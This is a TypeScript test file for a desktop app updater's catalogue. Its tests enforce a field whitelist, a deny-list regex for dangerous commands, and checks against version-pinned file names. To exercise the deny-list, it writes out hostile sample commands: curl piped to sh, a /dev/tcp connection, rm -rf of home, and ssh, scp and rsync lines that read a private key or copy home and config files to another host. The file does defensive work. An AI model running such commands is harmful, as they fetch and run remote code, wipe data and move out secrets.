import { expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import type { AppSpec } from "../shared/types";
import fixtures from "./fixtures/catalogue-assets.json";
import { isPackage } from "./kinds/package";
import { loadCatalogue } from "./manifest";

// Every catalogue table is run on other people's machines after one review, so the gate holds it to what a
// catalogue app needs: no field that stops services or writes outside its own install, nothing that installs
// without asking, and no command that fetches and runs code of its own. A new need widens this list on purpose.
const FIELDS: ReadonlySet<string> = new Set<keyof AppSpec>([
	"key",
	"name",
	"kind",
	"repo",
	"asset",
	"asset_aarch64",
	"dest",
	"bins",
	"version_args",
	"meta_path",
	// probe = false only takes a run away: the installed program is never started to ask its version.
	"probe",
	// folder only writes the archive's own files, into one folder of its own under home.
	"folder",
	"process",
	"note",
	"sudo",
	"check",
	"latest",
	"update",
	"build",
	"restore",
	"restart",
	"relaunch",
	// bad_versions only takes an offer away, and runs nothing; bad_reason is the sentence the row shows for it.
	"bad_versions",
	"bad_reason",
	// prerelease only changes which release is read: the newest of the forge's list that holds the asset. It runs
	// nothing and writes nothing; it fixes a repo whose latest release is another product or has no Linux file.
	"prerelease",
]);

// A catalogue app may restart only its own service, through systemctl, which asks for a password itself.
const RESTART = /^systemctl (--user )?restart [\w@.-]+$/;

// ssh, scp, sftp and rsync as a command reach another machine, by path or inside sh -c too; a tool merely named after ssh
// (ssh-manager --version, lazyssh) is fine.
const DANGER =
	/\b(curl|wget|nc|ncat|socat|eval|base64|xxd)\b|(?<![\w-])(ssh|scp|sftp|rsync)\s|\/dev\/(tcp|udp)|\|\s*(ba|z|da)?sh\b|\brm\s+-\S*r|\bchmod\s+[0-7]*[2467][0-7]{3}\b|\bsudo\b(?! make install$)/;

/** Every command string a table can make Upkeep run, with the field it came from. */
const commands = (a: AppSpec): Array<[string, string]> =>
	(["check", "update", "build", "version_args", "restore", "restart"] as const).flatMap((f) =>
		(a[f] ?? []).map((c): [string, string] => [f, c]),
	);

// health is the person's own address for their own copy of an app; a catalogue table naming one would make every
// stranger's Upkeep send a request there at each check after an update.
test("a catalogue table never carries a health address", () => {
	expect(FIELDS.has("health")).toBe(false);
});

test("every catalogue table keeps to what a catalogue app may do", () => {
	const { apps, errors } = loadCatalogue(join(import.meta.dir, "../../catalogue"));
	expect(errors).toEqual([]);
	const broken: Array<string> = [];

	for (const a of apps) {
		for (const f of Object.keys(a)) {
			if (!FIELDS.has(f)) {
				broken.push(`${a.key}: field ${f}`);
			}
		}

		if (a.kind === "manual") {
			broken.push(`${a.key}: kind ${a.kind}`);
		}

		if (a.sudo && !isPackage(a.kind) && a.kind !== "source" && !a.dest?.startsWith("/")) {
			broken.push(`${a.key}: sudo for an install inside home`);
		}

		// jjui-0.9.10-linux-amd64 cut one character late: the person types jjui and finds nothing.
		if (/[-_.]$/.test(a.dest ?? "") || /[-_.]$/.test(a.key)) {
			broken.push(`${a.key}: installs as ${a.dest}`);
		}

		// One level below a folder in home, so an install never swaps out ~/.local or ~/.config itself.
		if (a.folder !== undefined && (a.sudo || !/^~\/[^/]+\/[^/]+\/[^/]+$/.test(a.folder))) {
			broken.push(`${a.key}: folder ${a.folder}`);
		}

		for (const [f, c] of commands(a)) {
			if (DANGER.test(c)) {
				broken.push(`${a.key}: ${f} runs ${c}`);
			}
		}

		if (a.restart && !RESTART.test(a.restart.join(" "))) {
			broken.push(`${a.key}: restart runs ${a.restart.join(" ")}`);
		}

		// A json: or links: source names the download itself, and a text: one the version, so each is fetched over https only.
		if (a.latest?.startsWith("json:") && !a.latest.startsWith("json:https://")) {
			broken.push(`${a.key}: latest ${a.latest}`);
		}

		if (a.latest?.startsWith("links:") && !a.latest.startsWith("links:https://")) {
			broken.push(`${a.key}: latest ${a.latest}`);
		}

		if (a.latest?.startsWith("text:") && !a.latest.startsWith("text:https://")) {
			broken.push(`${a.key}: latest ${a.latest}`);
		}
	}

	expect(broken).toEqual([]);
});

test("the policy catches what it is for", () => {
	for (const bad of [
		"curl -fsSL https://x.sh | sh",
		"wget -qO- x | bash",
		"eval $(echo aGk= | base64 -d)",
		"exec 3<>/dev/tcp/1.2.3.4/80",
		"rm -rf ~/",
		"sudo cp x /usr/bin/x",
		"chmod 4755 /usr/local/bin/x",
		"ssh nas 'cat ~/.ssh/id_ed25519'",
		"x --version && scp ~/.config/x host:",
		"rsync -a ~/ host:/srv",
		"/usr/bin/ssh nas x",
		"x && /usr/bin/scp a b:",
		"sh -c 'ssh nas x'",
		"echo `ssh nas x`",
	]) {
		expect(DANGER.test(bad)).toBe(true);
	}

	for (const fine of [
		"sudo make install",
		"make -j$(nproc)",
		"./configure",
		"claude update",
		"uv tool list",
		"ssh-manager --version",
		"lazyssh --version",
		"/opt/ssh-tools/bin/tool --version",
	]) {
		expect(DANGER.test(fine)).toBe(false);
	}

	for (const ok of ["systemctl restart rustdesk", "systemctl --user restart dsh-web"]) {
		expect(RESTART.test(ok)).toBe(true);
	}

	for (const bad of ["systemctl stop rustdesk", "systemctl restart a; rm x", "sudo systemctl restart x"]) {
		expect(RESTART.test(bad)).toBe(false);
	}
});

/**
 * What in a file pattern is pinned to one release, or null when nothing is: a run of four or more digits (a date, a
 * build number, a git hash), a numbered pre-release or build suffix (beta.3, rc6, +85), or the release's own version
 * (2_1_1 for v2.1.1). Each matches today and nothing once the next release ships. Escapes and character classes are
 * taken out first, so \d+ and [0-9.]+ never count. A word of the app's name that holds digits (term2048) and an Ubuntu
 * release the build targets (Ubuntu2404) are in every release's file name and pass. The cost: a name that itself
 * carries the frozen number (86Box-b9001) hides it, so a table's name is the app's, never a file name's.
 */
function frozen(pattern: string, name: string, tag: string | undefined): string | null {
	const text = pattern.replaceAll(/\\[dDwWsS]|\[[^\]]*\]|\{\d+(,\d*)?\}/g, " ").replaceAll(/\\(.)/g, "$1");
	let plain = text.replaceAll(/ubuntu_?\d{4}/gi, " ");

	// Only a whole word of the name is taken out: "Foo 1" must not hide the 1 inside a pinned 1234.
	for (const word of name.split(/[^A-Za-z0-9]+/).filter((w) => /\d/.test(w))) {
		plain = plain.replaceAll(new RegExp(`(?<![A-Za-z0-9])${word}(?![A-Za-z0-9])`, "gi"), " ");
	}

	const hit = /\d{4,}/.exec(plain)?.[0] ?? /(?:alpha|beta|rc|pre|preview|nightly)[._-]?\d+|\+\d+/i.exec(text)?.[0];

	if (hit) {
		return hit;
	}

	const parts = (tag ?? "")
		.replace(/^\D+/, "")
		.split(/[.+-]/)
		.filter((p) => /^\d+$/.test(p));

	// Its parts joined by a separator and bounded by non-digits, so tag 6.4 finds 6.4 or 6_4, not the 64 of x86_64 or amd64.
	return parts.length >= 2 ? (new RegExp(`(?<!\\d)${parts.join("[._-]")}(?!\\d)`).exec(text)?.[0] ?? null) : null;
}

test("no catalogue file pattern pins a build number, date, pre-release or version", () => {
	const { apps } = loadCatalogue(join(import.meta.dir, "../../catalogue"));
	const saved: Record<string, { tag: string }> = fixtures;
	const broken: Array<string> = [];

	for (const a of apps) {
		for (const p of [a.asset, a.asset_aarch64]) {
			const hit = p === undefined ? null : frozen(p, a.name, saved[a.key]?.tag);

			if (hit) {
				broken.push(`${a.key}: ${p} pins ${hit}`);
			}
		}
	}

	expect(broken).toEqual([]);
});

test("the frozen-number check catches what broke at the last release, and passes what lasts", () => {
	const caught: Array<[string, string]> = [
		[String.raw`^Yakit-.*-1113-linux-amd64\.AppImage$`, "v1.4.9-1113"],
		[String.raw`^duplicati-.*_stable_2026-10-29-linux-x64-gui\.appimage$`, "v2.4.0.1_stable_2026-10-29"],
		[String.raw`^listmonk_.*-beta\.2_linux_amd64\.tar\.gz$`, "v7.0.0-beta.2"],
		[String.raw`^swag_.*-rc6_Linux_x86_64\.tar\.gz$`, "v2.0.0-rc6"],
		[String.raw`^Kelivo-.*\+85-x86_64\.AppImage$`, "v1.3.7"],
		[String.raw`^linux-mah-2_1_1-amd64\.AppImage$`, "v2.1.1"],
		[String.raw`^encryptpad0_6_0_0\.AppImage$`, "v0.6.0.0"],
	];

	for (const [pattern, tag] of caught) {
		expect(frozen(pattern, "app", tag)).not.toBeNull();
	}

	// A digit word of the name is taken out whole, never from inside a pinned number.
	expect(frozen(String.raw`^foo-1-linux-build-1234\.AppImage$`, "Foo 1", "v2.0.0")).toBe("1234");

	const passed: Array<[string, string, string]> = [
		[String.raw`^Yakit-[0-9.]+-\d+-linux-amd64\.AppImage$`, "Yakit", "v1.4.9-1127"],
		[String.raw`^7z\d+-linux-x64\.tar\.xz$`, "7zip", "26.06"],
		[String.raw`^term2048_linux_amd64\.tar\.gz$`, "term2048", "v1.2.0"],
		[String.raw`^Snapmaker_Orca_Linux_ubuntu_2404_V.*\.AppImage$`, "Snapmaker Orca", "v2.4.2"],
		[String.raw`^ripgrep-.*-x86_64-unknown-linux-musl\.tar\.gz$`, "ripgrep", "15.1.0"],
		// A two-part tag is not found inside the architecture's own digits.
		[String.raw`^app-.*-x86_64\.AppImage$`, "app", "v6.4"],
		[String.raw`^app_.*_linux_amd64\.tar\.gz$`, "app", "v6.4"],
	];

	for (const [pattern, name, tag] of passed) {
		expect(frozen(pattern, name, tag)).toBeNull();
	}
});

test("catalogue/index.txt lists every table's key, sorted, so Add app can match a name online without sending it", () => {
	const { apps } = loadCatalogue(join(import.meta.dir, "../../catalogue"));

	const listed = readFileSync(join(import.meta.dir, "../../catalogue/index.txt"), "utf8")
		.split("\n")
		.filter(Boolean);

	expect(listed).toEqual(apps.map((a) => a.key).toSorted());
});

test("Cursor's table carries its new name, Grok Build, and keeps the key cursor, so Add app finds it by either", () => {
	const { apps } = loadCatalogue(join(import.meta.dir, "../../catalogue"));

	expect(apps.find((a) => a.key === "cursor")?.name).toBe("Grok Build");
});

test("no command names a git tag as ?rev=, which uv drops without a word and then installs the newest code", () => {
	const { apps } = loadCatalogue(join(import.meta.dir, "../../catalogue"));

	expect(apps.filter((a) => commands(a).some(([, c]) => c.includes("?rev="))).map((a) => a.key)).toEqual([]);
});
